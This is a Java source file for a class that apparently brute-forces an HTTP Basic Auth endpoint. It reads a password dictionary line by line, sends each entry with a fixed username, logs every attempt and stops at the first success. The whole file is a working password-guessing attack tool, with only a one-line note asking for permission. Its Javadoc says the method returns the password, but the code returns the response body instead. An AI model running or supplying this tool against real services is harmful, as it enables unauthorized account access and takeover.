package com.passwordapi;

import java.io.BufferedReader;
import java.io.File;
import java.io.FileReader;
import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.nio.charset.StandardCharsets;
import java.util.Base64;

/**
 * Handles the brute-force authentication attempts against the target API.
 * <p>
 * Reads a dictionary file line by line and attempts HTTP Basic Authentication
 * using each entry as the password for the configured username.
 * </p>
 *
 * <h3>Usage Example</h3>
 * <pre>{@code
 * Authenticator auth = new Authenticator("http://example.com/api/authenticate", "John");
 * String password = auth.tryPasswords(new File("dict.txt"));
 * if (password != null) {
 *     System.out.println("Found password: " + password);
 * }
 * }</pre>
 *
 * <p>
 * <strong>Note:</strong> This class makes live network requests and should only be
 * used in controlled environments with permission.
 * </p>
 *
 * @author itwizz
 * @version 1.0.0
 */
public class Authenticator {
    private final String url;
    private final String username;

    /**
     * Constructs an Authenticator with the given API URL and username.
     *
     * @param url      The target authentication endpoint
     * @param username The username to attempt authentication with
     */
    public Authenticator(String url, String username) {
        this.url = url;
        this.username = username;
    }

    /**
     * Attempts authentication with each password in the given dictionary file.
     * Stops and returns the password immediately upon success.
     *
     * @param dictionaryFile The generated dictionary file containing passwords to try
     * @return The first password that successfully authenticates, or {@code null} if none succeed
     * @throws Exception if there is an I/O or network error during execution
     */
    public String tryPasswords(File dictionaryFile) throws Exception {
        try (BufferedReader reader = new BufferedReader(new FileReader(dictionaryFile))) {
            String password;
            HttpClient client = HttpClient.newHttpClient();
            int index = 1;

            while ((password = reader.readLine()) != null) {
                password = password.trim();
                // Go to next line if password is empty.
                if (password.isEmpty()) continue;

                System.out.println("Attempt #" + index + " with password: '" + password + "'");
                String auth = username + ":" + password;
                String encodedAuth = Base64.getEncoder().encodeToString(auth.getBytes(StandardCharsets.UTF_8));
                String authHeader = "Basic " + encodedAuth;

                HttpRequest request = HttpRequest.newBuilder()
                        .uri(URI.create(url))
                        .header("Authorization", authHeader)
                        .GET()
                        .build();

                HttpResponse<String> response = client.send(request, HttpResponse.BodyHandlers.ofString());

                // Bail immediately with temp url on success.
                if (response.statusCode() == 200) {
                    System.out.println("Password found: " + password);
                    System.out.println("Temporary URL: " + response.body());
                    return response.body().trim();
                } else {
                    System.out.println(index + ": Failed with password: " + password + " Status: " + response.statusCode());
                }

                index++;
            }
        }
        return null;
    }
}
